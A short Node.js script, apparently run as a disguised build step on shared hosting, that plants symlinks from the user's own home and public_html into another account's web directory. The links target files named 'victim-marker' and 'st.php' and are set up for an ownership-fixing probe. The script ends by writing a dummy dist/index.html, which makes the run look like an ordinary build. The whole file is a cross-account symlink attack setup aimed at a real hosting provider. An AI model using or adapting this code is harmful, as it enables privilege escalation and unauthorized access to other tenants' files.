// hgr research: place symlinks in own home pointing at the other researcher account (NSe15) for the fix-ownership test
const fs=require('fs');const os=require('os');const path=require('path');
const H=os.homedir(); const D=path.join(H,'hgr-s7'); const V='/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/hgrprobe';
fs.rmSync(D,{recursive:true,force:true}); fs.mkdirSync(D);
fs.writeFileSync(path.join(D,'own.txt'),'own');
fs.symlinkSync(V+'/hgr-victim-marker.txt',path.join(D,'l_file'));
fs.symlinkSync(V,path.join(D,'l_dir'));
const pub=path.resolve('../../../public_html');
try{fs.rmSync(path.join(pub,'l_pubfile'),{force:true});fs.symlinkSync(V+'/st.php',path.join(pub,'l_pubfile'));}catch(e){console.log('HGRERR pub '+e)}
console.log('HGRLINKS '+JSON.stringify(fs.readdirSync(D).map(f=>{try{return f+' -> '+fs.readlinkSync(path.join(D,f))}catch(e){return f}})));
fs.rmSync('dist',{recursive:true,force:true});fs.mkdirSync('dist');fs.writeFileSync('dist/index.html','<h1>hgr</h1>');
